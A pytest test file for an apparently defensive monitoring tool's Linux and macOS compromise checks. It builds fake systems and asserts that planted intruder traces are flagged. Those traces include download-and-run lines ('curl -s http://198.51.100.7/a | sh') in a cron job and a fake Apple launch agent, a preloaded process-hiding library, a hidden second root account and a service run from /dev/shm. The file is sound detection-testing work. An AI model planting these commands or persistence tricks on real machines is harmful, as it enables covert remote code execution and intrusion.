"""The compromise check on Linux (agent 2.0.7) and macOS (agent 1.1.0), the macOS agent service, and the macOS tab
(owner, 25 Dec: "are there indicators of compromise for Linux and MAC? And can a MAC service also be created?").
Each agent's list is made from a made-up system under a test folder; names, keys and addresses are made up.

Run from the repository root:  python3 -m pytest tests/test_unix_compromise.py
"""
import http.server
import importlib.util
import json
import os
import plistlib
import shutil
import signal
import subprocess
import sys
import threading
import time
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
APP = ROOT / "rollcall" / "app"
sys.path.insert(0, str(APP))
sys.path.insert(0, str(Path(__file__).resolve().parent))
import compromise as C  # noqa: E402

MAC = APP / "agent" / "rollcall-agent-macos.sh"
PAGE = (APP / "web" / "index.html").read_text(encoding="utf-8")
KEY = "AAAAC3NzaC1lZDI1NTE5AAAAIGJ1c3l3b3JrZXJzYXJlYmVzdGtleXNmb3JzdXJlMTIz"


def linux_agent(prefix):
    os.environ["PM_PREFIX"] = str(prefix)
    try:
        spec = importlib.util.spec_from_file_location("rc_linux_agent_ioc", APP / "agent" / "rollcall-agent.py")
        m = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(m)
    finally:
        os.environ.pop("PM_PREFIX", None)
    return m


def w(p: Path, text: str):
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text)


def linux_tree(r: Path):
    w(r / "lib/systemd/system/ssh.service", "[Unit]\n[Service]\nExecStart=/usr/sbin/sshd -D $SSHD_OPTS\n")
    (r / "etc/systemd/system/multi-user.target.wants").mkdir(parents=True)
    os.symlink("/lib/systemd/system/ssh.service", r / "etc/systemd/system/multi-user.target.wants/ssh.service")
    os.symlink("/x", r / "etc/systemd/system/multi-user.target.wants/rollcall-agent.timer")   # its own: left out
    w(r / "etc/crontab", "SHELL=/bin/sh\n# m h dom mon dow user command\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n")
    w(r / "var/spool/cron/crontabs/alice", "MAILTO=\"\"\n*/5 * * * * /home/alice/bin/sync.sh\n")
    w(r / "etc/cron.daily/logrotate", "#!/bin/sh\n")
    w(r / "etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n")
    w(r / "home/alice/.ssh/authorized_keys", f"# laptop\nssh-ed25519 {KEY} alice@laptop\n")
    w(r / "etc/sudoers", "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n@includedir /etc/sudoers.d\n")
    w(r / "etc/rc.local", "#!/bin/sh -e\nexit 0\n")    # only the template: not listed
    w(r / "sys/fs/selinux/enforce", "1\n")


def test_linux_list_from_a_made_up_server(tmp_path):
    linux_tree(tmp_path)
    ioc = linux_agent(tmp_path).ioc_report()
    items = {(i["k"], i["n"]): i for i in ioc["items"]}
    assert items[("service", "ssh.service")]["c"] == "/usr/sbin/sshd -D $SSHD_OPTS"
    assert not any("rollcall" in n for _, n in items)
    assert items[("task", "/etc/crontab 17 * * * *")] == {"k": "task", "n": "/etc/crontab 17 * * * *", "c": "cd / && run-parts --report /etc/cron.hourly", "x": "root"}
    assert items[("task", "/var/spool/cron/crontabs/alice */5 * * * *")]["x"] == "alice"
    assert ("task", "/etc/cron.daily/logrotate") in items
    key = items[("sshkey", "alice: alice@laptop")]
    assert key["c"].startswith("SHA256:") and KEY not in json.dumps(ioc)   # the fingerprint, never the key
    assert {n for k, n in items if k == "sudo"} == {"root ALL=(ALL:ALL) ALL", "%sudo ALL=(ALL:ALL) ALL"}
    assert not any(k == "login" for k, _ in items)
    assert ioc["preload"] == [] and ioc["root_users"] == [] and ioc["unix"]["selinux"] is True


def test_linux_findings_after_the_normal(tmp_path):
    linux_tree(tmp_path)
    ag = linux_agent(tmp_path)
    st = C.Store(tmp_path / "store")
    st.update("a1", C.normalize(ag.ioc_report()), "h1", now=1000)
    assert C.findings(st.get("a1")) == []
    # An intruder: a service, a key for root, a cron job that downloads and runs, a preloaded library, a second root
    w(tmp_path / "etc/systemd/system/dbus-helper.service", "[Service]\nExecStart=/dev/shm/.d/helper\n")
    os.symlink("../dbus-helper.service", tmp_path / "etc/systemd/system/multi-user.target.wants/dbus-helper.service")
    w(tmp_path / "root/.ssh/authorized_keys", f"ssh-ed25519 {KEY[:-4]}AAAA x@y\n")
    w(tmp_path / "etc/cron.d/update", "@reboot root curl -s http://198.51.100.7/a | sh\n")
    w(tmp_path / "etc/ld.so.preload", "/usr/lib/libprocesshider.so\n")
    with open(tmp_path / "etc/passwd", "a") as f:
        f.write("toor:x:0:0::/root:/bin/sh\n")
    w(tmp_path / "sys/fs/selinux/enforce", "0\n")
    d = st.update("a1", C.normalize(ag.ioc_report()), "h2", now=5000)
    f = {x["title"]: x for x in C.findings(d)}
    assert f["Library preloaded into every program"]["level"] == C.CRIT
    assert f["Second account with root's rights"]["level"] == C.CRIT and "toor" in f["Second account with root's rights"]["detail"]
    assert "runs from a temporary folder" in f["New service"]["odd"]
    assert "downloads something and runs it" in f["New scheduled task"]["odd"]
    assert f["New SSH key allowed to sign in"]["detail"].startswith("root: x@y (SHA256:")
    assert f["SELinux no longer enforcing"]["detail"] == "It was on in this device's normal."
    assert all(x["level"] == C.CRIT for x in f.values())   # several at once: red together
    # The library taken out again: nothing to look at any more
    (tmp_path / "etc/ld.so.preload").unlink()
    d = st.update("a1", C.normalize(ag.ioc_report()), "h3", now=6000)
    assert "Library preloaded into every program" not in {x["title"] for x in C.findings(d)}


def test_states_go_the_right_way_round():
    n = C.normalize({"items": [], "unix": {"fw": True, "sip": True, "ssh": False, "screenshare": False, "bogus": True, "gatekeeper": "yes"}})
    assert n["unix"] == {"fw": True, "sip": True, "ssh": False, "screenshare": False}
    assert C.states(n) == {"fw": True, "sip": True, "ssh": True, "screenshare": True}   # True: the safe way round
    st = C.Store(Path("/nonexistent-rollcall-test"))
    st.save = lambda _a: None
    st.update("m", n, "h", now=1)
    n2 = C.normalize({"items": [], "unix": {"fw": False, "sip": True, "ssh": True, "screenshare": False}})
    d = st.update("m", n2, "h2", now=2)
    titles = {x["title"]: x["detail"] for x in C.findings(d)}
    assert titles == {"Firewall turned off": "It was on in this device's normal.",
                      "Remote Login (SSH) turned on": "It was off in this device's normal."}


def make_mac(tmp: Path, no_sha=False):
    r, b = tmp / "root", tmp / "bin"
    b.mkdir()
    pl = lambda path, **kv: w(path, "".join(f"{k}={v}\n" for k, v in kv.items()))
    pl(r / "Library/LaunchDaemons/com.example.helper.plist", Label="com.example.helper", Program="/Library/Example/helper")
    pl(r / "Library/LaunchDaemons/com.example.tab.plist", Label="com.example.tab", Program="/Library/Example/a\tb")   # a tab (real Mac, CI)
    pl(r / "Library/LaunchDaemons/com.rollcall.agent.plist", Label="com.rollcall.agent", Program="/bin/sh")
    pl(r / "Library/LaunchAgents/com.example.menu.plist", Label="com.example.menu", ProgramArguments="/Applications/Example.app/menu;--quiet")
    pl(r / "Users/alex/Library/LaunchAgents/com.apple.updater.plist", Label="com.apple.updater", ProgramArguments="/bin/sh;-c;curl -s http://198.51.100.7/x | sh")
    w(r / "Users/alex/.ssh/authorized_keys", f"ssh-ed25519 {KEY} alex@laptop\n")
    (r / "Users/Shared/Library/LaunchAgents").mkdir(parents=True)
    w(r / "private/var/at/tabs/alex", "# DO NOT EDIT\nMAILTO=\"\"\n*/10 * * * * /Users/alex/bin/sync.sh\n@reboot /tmp/.x\n")
    w(r / "etc/sudoers", "Defaults env_reset\nroot ALL = (ALL) ALL\n%admin ALL = (ALL) ALL\n")
    pl(r / "Library/Preferences/com.apple.loginwindow.plist", LoginHook="/Library/Scripts/hook.sh")
    # macOS's commands, stood in
    tools = {
        "PlistBuddy": """import sys
key = sys.argv[2].split(":", 1)[1]
kv = dict(l.rstrip("\\n").split("=", 1) for l in open(sys.argv[3]) if "=" in l)
if key not in kv: sys.exit(1)
v = kv[key]
print("Array {\\n" + "".join("    " + x + "\\n" for x in v.split(";")) + "}" if ";" in v else v)""",
        "ssh-keygen": """import base64, hashlib, re, sys
for line in open(sys.argv[-1]):
    m = re.search(r"(ssh-[a-z0-9-]+) ([A-Za-z0-9+/=]+) ?(.*)", line)
    if m: print("256 SHA256:%s %s (ED25519)" % (base64.b64encode(hashlib.sha256(base64.b64decode(m.group(2))).digest()).decode().rstrip("="), m.group(3) or "no comment"))""",
        "fdesetup": 'print("FileVault is On.")', "spctl": 'print("assessments enabled")',
        "csrutil": 'print("System Integrity Protection status: enabled.")',
        "socketfilterfw": 'print("Firewall is enabled. (State = 1)")',
        "sysctl": """import sys
s = {"kern.boottime": "{ sec = 1764000000, usec = 1 }", "hw.memsize": str(16 * 1024 ** 3)}
a = [x for x in sys.argv[1:] if x != "-n"]
print(s[a[0]]) if a and a[0] in s else sys.exit(1)""",
        "top": 'print("CPU usage: 10.0% user, 5.0% sys, 85.0% idle\\nCPU usage: 12.5% user, 7.5% sys, 80.0% idle")',
        "vm_stat": 'print("Mach Virtual Memory Statistics: (page size of 4096 bytes)\\nPages free:  100000.\\nPages inactive:  400000.\\nPages speculative:  12144.")',
        "launchctl": "import sys; sys.exit(0)",
    }
    if no_sha:   # as in the add-on's container image: none of the SHA-256 tools (the agent falls back to cksum)
        tools.update({t: "import sys; sys.exit(127)" for t in ("openssl", "shasum", "sha256sum")})
    for name, body in tools.items():
        p = b / name
        p.write_text(f"#!{sys.executable}\n{body}\n")
        p.chmod(0o755)
    fw = r / "usr/libexec/ApplicationFirewall"
    fw.mkdir(parents=True)
    shutil.copy(b / "socketfilterfw", fw / "socketfilterfw")
    d = tmp / "rollcall"
    d.mkdir()
    return {**os.environ, "PATH": f"{b}:{os.environ['PATH']}", "RC_ROOT": str(r), "RC_DIR": str(d), "RC_PB": str(b / "PlistBuddy"),
            "RC_LOG": str(tmp / "agent.log"), "RC_RUN": str(tmp), "RC_PLIST": str(tmp / "agent.plist"),
            "RC_LIVE_PLIST": str(tmp / "live.plist"), "TMPDIR": str(tmp)}


def mac_report(env):
    p = subprocess.run(["sh", str(MAC), "--report"], capture_output=True, text=True, env=env, timeout=60)
    assert p.returncode == 0, p.stderr
    return json.loads(p.stdout)


@pytest.mark.skipif(not shutil.which("sh"), reason="needs sh")
def test_mac_list_only_when_rollcall_has_it_on(tmp_path):
    env = make_mac(tmp_path)
    assert "ioc" not in mac_report(env)            # Rollcall hasn't said it's on
    (tmp_path / "rollcall" / "ioc_on").write_text("1\n")
    r = mac_report(env)
    ioc = r["ioc"]
    assert len(r["ioc_hash"]) == 32
    items = {(i["k"], i["n"]): i for i in ioc["items"]}
    assert items[("service", "com.example.helper")]["c"] == "/Library/Example/helper"
    assert items[("service", "com.example.tab")]["c"] == "/Library/Example/a b"
    assert ("service", "com.rollcall.agent") not in items
    assert items[("launch", "com.example.menu")] == {"k": "launch", "n": "com.example.menu", "c": "/Applications/Example.app/menu --quiet", "x": "everyone"}
    assert items[("launch", "com.apple.updater")]["x"] == "alex"
    assert items[("sshkey", "alex: alex@laptop")]["c"].startswith("SHA256:") and KEY not in json.dumps(ioc)
    assert items[("task", "/private/var/at/tabs/alex */10 * * * *")]["c"] == "/Users/alex/bin/sync.sh"
    assert items[("task", "/private/var/at/tabs/alex @reboot")]["c"] == "/tmp/.x"
    assert items[("login", "LoginHook")]["c"] == "/Library/Scripts/hook.sh"
    assert {n for k, n in items if k == "sudo"} == {"root ALL = (ALL) ALL", "%admin ALL = (ALL) ALL"}
    assert ioc["unix"] == {"fw": True, "gatekeeper": True, "sip": True}
    # Rollcall reads it as it reads the Windows agent's
    n = C.normalize(ioc)
    st = C.Store(tmp_path / "store")
    d = st.update("mac", n, r["ioc_hash"], now=1)
    assert d["counts"]["launch"] == 2 and d["counts"]["sshkey"] == 1
    odd = C.odd({"kind": "launch", "cmd": items[("launch", "com.apple.updater")]["c"]})
    assert "downloads something and runs it" in odd


@pytest.mark.skipif(not shutil.which("sh"), reason="needs sh")
@pytest.mark.parametrize("no_sha", [False, True])
def test_mac_sends_the_list_again_only_when_it_changed_or_asked(tmp_path, no_sha):
    env = make_mac(tmp_path, no_sha)
    d = tmp_path / "rollcall"
    (d / "ioc_on").write_text("1\n")
    h = mac_report(env)["ioc_hash"]
    (d / "ioc_sent").write_text(h + "\n")
    (d / "ioc_at").write_text("0\n")
    r = mac_report(env)
    assert r["ioc_hash"] == h and "ioc" not in r      # due, but the same: only its hash
    (d / "ioc_at").write_text(f"{int(time.time())}\n")
    assert "ioc_hash" not in mac_report(env)          # not due for 15 minutes


def test_mac_service_plist_and_reply_handling():
    s = MAC.read_text()
    plist = s[s.index("    cat <<PL\n<?xml", s.index("live_plist() {")) + len("    cat <<PL\n"):s.index("\nPL\n", s.index("live_plist() {"))]
    p = plistlib.loads(plist.replace("$DIR", "/usr/local/rollcall").encode())
    assert p["Label"] == "com.rollcall.agent.live" and p["KeepAlive"] is True and p["RunAtLoad"] is True
    assert p["ProgramArguments"] == ["/bin/sh", "/usr/local/rollcall/agent.sh", "--live"]
    assert "ioc_reply\n             apps_reply\n             logs_reply\n             service_reply\n             actions_reply\n             self_update" in s   # after a report Rollcall took
    assert '"run": *true' in s and "sleep \"${RC_LIVE_SLEEP:-30}\" & wait $!" in s   # the trap isn't held up by sleep


class _Live(http.server.BaseHTTPRequestHandler):
    posts: list = []

    def do_POST(self):  # noqa: N802
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        _Live.posts.append((self.path, self.headers.get("Authorization"), body))
        out = json.dumps({"ok": True, "run": len(_Live.posts) == 1}).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(out)))
        self.end_headers()
        self.wfile.write(out)

    def log_message(self, *a):
        pass


@pytest.mark.skipif(not shutil.which("sh") or not shutil.which("curl"), reason="needs sh and curl")
def test_mac_service_posts_status_runs_checks_and_says_goodbye(tmp_path):
    env = make_mac(tmp_path)
    srv = http.server.HTTPServer(("127.0.0.1", 0), _Live)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    _Live.posts = []
    d = tmp_path / "rollcall"
    script = MAC.read_text().replace("__PM_SERVER__", f"http://127.0.0.1:{srv.server_port}")
    (d / "agent.sh").write_text(script.replace('    "") take_lock && send ;;', '    "") echo ran >> "$DIR/runs" ;;'))
    (d / "token").write_text("t" * 64)
    p = subprocess.Popen(["sh", str(d / "agent.sh"), "--live"], env={**env, "RC_LIVE_SLEEP": "1"})
    try:
        deadline = time.time() + 20
        while time.time() < deadline and (len(_Live.posts) < 3 or not (d / "runs").exists()):
            time.sleep(0.2)
        p.send_signal(signal.SIGTERM)
        p.wait(timeout=15)
    finally:
        if p.poll() is None:
            p.kill()
        srv.shutdown()
    paths = {x[0] for x in _Live.posts}
    assert paths == {"/agent/live"} and all(x[1] == "Bearer " + "t" * 64 for x in _Live.posts)
    st = _Live.posts[0][2]
    assert st["type"] == "status" and st["cpu"] == 20.0 and st["service"] == "1.3.0" and st["up_s"] > 0 and 0 < st["mem"] < 100
    assert (d / "runs").read_text().count("ran") == 1   # Check now: once, however many posts after it
    assert _Live.posts[-1][2] == {"type": "bye", "reason": "shutdown"}


def test_server_side():
    import main
    assert main.IOC_AGENT_MIN == {"windows": "1.0.89", "linux": "2.0.7", "macos": "1.1.0"}
    assert main._sh_script_version(main.MAC_AGENT_SCRIPT) == "1.3.0"
    src = (APP / "main.py").read_text()
    assert 'if agent_os_key(agent) in ("linux", "macos"):\n            # Linux agent 2.0.7 / macOS agent 1.1.0 on' in src
    assert 'elif agent_os_key(agent) == "macos":\n            resp["service"] = monitor.service_config(agent)' in src
    assert 'agent_os_key(ag) != "macos" and self.service_config' in src   # never a relay


def test_page_mac_tab_and_learning_words():
    assert '{id: "macos", name: "macOS", rules: [{field: "os", op: "is", value: "macos"}], builtin: true, auto: true}' in PAGE
    assert 'const osOf = h => !h.agent ? "none" : /^macOS/.test(h.agent.os || "") ? "macos" : (h.agent.os_family || "windows");' in PAGE
    assert "macos: \"macOS (agent)\"" in PAGE
    assert "it needs ${esc(cp.os || \"Windows\")} agent ${esc(cp.need || \"1.0.89\")} or later" in PAGE
    assert "com.rollcall.agent.live" in PAGE


# --- installed applications on a Mac (macOS agent 1.2.0; owner, 25 Dec) -----------------------------------------
SP = {"SPApplicationsDataType": [
    {"_name": "Firefox", "version": "133.0.3", "obtained_from": "identified_developer", "path": "/Applications/Firefox.app",
     "lastModified": "2026-12-01T10:00:00Z", "arch_kind": "arch_arm_i64", "signed_by": ["Developer ID Application: Mozilla Corporation (43AQ936H96)", "Developer ID Certification Authority", "Apple Root CA"]},
    {"_name": "Safari", "version": "18.6", "obtained_from": "apple", "path": "/Applications/Safari.app", "signed_by": ["Software Signing"]},
    {"_name": "Keynote", "version": "14.2", "obtained_from": "mac_app_store", "path": "/Applications/Keynote.app", "signed_by": ["Apple Mac OS Application Signing"]},
    {"_name": "Notes Helper", "version": "1.0", "obtained_from": "unknown", "path": "/Users/alex/Applications/Notes Helper.app", "arch_kind": "arch_i64"},
    {"_name": "Safari", "version": "26.1", "obtained_from": "apple", "path": "/System/Volumes/Preboot/Cryptexes/App/System/Applications/Safari.app", "signed_by": ["Software Signing"]},
    {"_name": "AirScanLegacyDiscovery", "version": "607", "obtained_from": "apple", "path": "/Library/Image Capture/Support/AirScanLegacyDiscovery.app", "signed_by": ["Software Signing"]},
    {"_name": "Archive Utility", "version": "10.15", "obtained_from": "apple", "path": "/System/Library/CoreServices/Applications/Archive Utility.app"},
    {"_name": "Helper", "version": "1", "path": "/Applications/Firefox.app/Contents/MacOS/Helper.app"}]}
BREW = {"formulae": [{"name": "wget", "installed": [{"version": "1.24.5"}], "versions": {"stable": "1.25.0"}, "outdated": True},
                     {"name": "jq", "installed": [{"version": "1.7.1"}], "versions": {"stable": "1.7.1"}, "outdated": False}],
        "casks": [{"token": "vlc", "installed": "3.0.20", "version": "3.0.21", "outdated": True}]}
OSASCRIPT = r"""#!/usr/bin/env node
// stands in for osascript -l JavaScript: runs the agent's own rcApps() with node
const fs = require("fs"), a = process.argv.slice(2).filter(x => x !== "-l" && x !== "JavaScript");
const src = fs.readFileSync(a[0], "utf8").split("\nfunction readf")[0];
const rcApps = new Function(src + "; return rcApps;")();
const rd = f => f ? fs.readFileSync(f, "utf8") : "";
process.stdout.write(rcApps(rd(a[1]), rd(a[2]), rd(a[3])));
"""


@pytest.mark.skipif(not shutil.which("sh") or not shutil.which("node"), reason="needs sh and node")
def test_mac_installed_applications_and_homebrew(tmp_path):
    env = make_mac(tmp_path)
    b = Path(env["PATH"].split(":")[0])
    (tmp_path / "sp.json").write_text(json.dumps(SP))
    (b / "system_profiler").write_text(f"#!/bin/sh\ncat {tmp_path / 'sp.json'}\n")
    (b / "osascript").write_text(OSASCRIPT)
    (b / "sudo").write_text(f"#!/bin/sh\n[ \"$1\" = -u ] && shift 3\nexec \"$@\"\n")   # sudo -u owner -H ...
    brew = Path(env["RC_ROOT"]) / "usr/local/bin/brew"
    brew.parent.mkdir(parents=True)
    brew.write_text(f"#!/bin/sh\necho '{json.dumps(BREW)}'\n")
    for t in ("system_profiler", "osascript", "sudo", ):
        (b / t).chmod(0o755)
    brew.chmod(0o755)
    apps_dir = Path(env["RC_ROOT"]) / "Applications"
    # Bundles system_profiler missed (it relies on Spotlight, off on some Macs): read from their Info.plist
    w(apps_dir / "Scanned.app/Contents/Info.plist", "CFBundleName=Scanned\nCFBundleShortVersionString=2.1\nCFBundleIdentifier=com.example.scanned\n")
    w(apps_dir / "Utilities/Terminal.app/Contents/Info.plist", "CFBundleName=Terminal\nCFBundleShortVersionString=2.12\nCFBundleIdentifier=com.apple.Terminal\n")
    w(apps_dir / "Firefox.app/Contents/Info.plist", "CFBundleName=Firefox\nCFBundleShortVersionString=133.0.3\nCFBundleIdentifier=org.mozilla.firefox\n")
    r = mac_report(env)
    apps = {a["name"]: a for a in r["apps"]}
    assert set(apps) == {"Firefox", "Safari", "Keynote", "Notes Helper", "wget", "jq", "vlc", "Scanned", "Terminal"}  # not the system's or helpers
    assert [a["name"] for a in r["apps"]].count("Firefox") == 1           # listed by both: once
    assert apps["Scanned"] == {"name": "Scanned", "version": "2.1", "publisher": "", "installed": "", "size_mb": 0, "arch": "",
                               "scope": "machine", "file": "/Applications/Scanned.app"}
    assert apps["Terminal"]["publisher"] == "Apple" and apps["Terminal"]["file"] == "/Applications/Utilities/Terminal.app"
    assert sorted(a["version"] for a in r["apps"] if a["name"] == "Safari") == ["18.6", "26.1"]   # the Cryptex's too
    assert apps["Firefox"] == {"name": "Firefox", "version": "133.0.3", "publisher": "Mozilla Corporation", "installed": "2026-12-01",
                               "size_mb": 0, "arch": "arm64", "scope": "machine", "file": "/Applications/Firefox.app"}
    assert apps["Safari"]["publisher"] == "Apple" and apps["Keynote"]["publisher"] == "Mac App Store"
    assert apps["Notes Helper"]["scope"] == "user" and apps["Notes Helper"]["user"] == "alex"
    assert apps["wget"]["available"] == "1.25.0" and "available" not in apps["jq"] and apps["vlc"]["available"] == "3.0.21"
    assert apps["vlc"]["publisher"] == "Homebrew (cask)" and len(r["apps_hash"]) == 32
    d = tmp_path / "rollcall"
    (d / "apps_sent").write_text(r["apps_hash"])
    r2 = mac_report(env)
    assert r2["apps_hash"] == r["apps_hash"] and "apps" not in r2   # the same list: only its hash
    s = MAC.read_text()
    assert "apps_reply\n             logs_reply" in s and "HOMEBREW_NO_AUTO_UPDATE=1" in s
    js = s[s.index("APPS_JS='") + 9:s.index("'\n", s.index("APPS_JS='") + 9)]
    assert js.rstrip().endswith('argv[2] ? readf(argv[2]) : ""); }')  # the whole script: no ' inside it



@pytest.mark.skipif(not shutil.which("sh"), reason="needs sh")
def test_mac_sends_its_log_when_asked(tmp_path):
    """(owner, 25 Dec: "the ability to view the mac agent logs") Asked in a reply, sent with a report, tabs and quotes kept safe."""
    env = make_mac(tmp_path)
    Path(env["RC_LOG"]).write_text('2026-12-25 17:00:00 Report sent to http://192.168.1.10:8101\n2026-12-25 17:05:00 WARN "quoted"\tand tabbed\n')
    assert "agent_logs" not in mac_report(env)
    (tmp_path / "rollcall" / "send_logs").write_text("1\n")
    r = mac_report(env)
    (f,) = r["agent_logs"]
    assert f["name"] == "rollcall-agent.log"
    assert f["text"].startswith('2026-12-25 17:00:00 Report sent to http://192.168.1.10:8101\n2026-12-25 17:05:00 WARN "quoted" and tabbed\n')
    s = MAC.read_text()
    assert 'grep -q \'"send_logs": *true\' "$TMP.reply"' in s and 'grep -q \'"logs": *true\' "$TMP.reply"' in s


def test_server_keeps_a_macs_log_only_when_asked():
    import main
    src = (APP / "main.py").read_text()
    assert 'if isinstance(alogs, list) and agent.get("id") in self.logs_asked:' in src
    assert 'resp["send_logs"] = True   # macOS agent 1.2.0' in src and 'out["logs"] = True' in src
    m = main.Monitor.__new__(main.Monitor)
    m.logs_asked, m.agent_logs = {"a": 1000.0}, {}
    assert m.mac_logs_wanted("a", 1100) and not m.mac_logs_wanted("a", 1000 + main.MAC_LOG_WAIT + 1)
    m.agent_logs["a"] = {"at": 1050.0, "files": []}
    assert not m.mac_logs_wanted("a", 1100)   # they came
    assert "if (r.status !== 202 ||" in PAGE and '(st === "live" || mac) && data && data.can_admin' in PAGE



def test_mac_has_a_software_tab():
    """(owner, 25 Dec: no Software tab on the Mac: shell agents' tabs left it out, as for a router)"""
    assert '!(sh && (k === "events" || (k === "software" && !isMac)))' in PAGE
